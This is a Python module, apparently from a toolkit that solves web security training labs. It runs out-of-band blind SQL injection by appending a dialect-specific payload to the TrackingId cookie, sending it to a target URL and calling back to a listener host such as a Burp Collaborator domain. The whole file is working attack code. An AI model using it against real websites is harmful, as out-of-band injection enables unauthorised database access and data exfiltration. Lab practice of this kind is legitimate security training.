from __future__ import annotations

import argparse
from typing import Callable
from urllib.parse import quote

from ..client import Target, base_parser
from .dialects import CANDIDATES, Dialect

Build = Callable[[Dialect], str | None]


def arg_parser() -> argparse.ArgumentParser:
    ap = argparse.ArgumentParser(parents=[base_parser()])
    ap.add_argument("listener", help="OOB listener hostname (e.g. Burp Collaborator domain)")
    return ap


def solve(args: argparse.Namespace, build: Build) -> list[str]:
    fired: list[str] = []
    with Target.from_url(args.url, session=args.session, http2=False) as target:
        tracking = target.grab_cookie("TrackingId") or "x"
        for dialect in CANDIDATES:
            suffix = build(dialect)
            if suffix is None:
                continue
            payload = quote(f"{tracking}' {suffix}", safe="")
            target.get("/", inject={"TrackingId": payload})
            fired.append(dialect.name)
    return fired
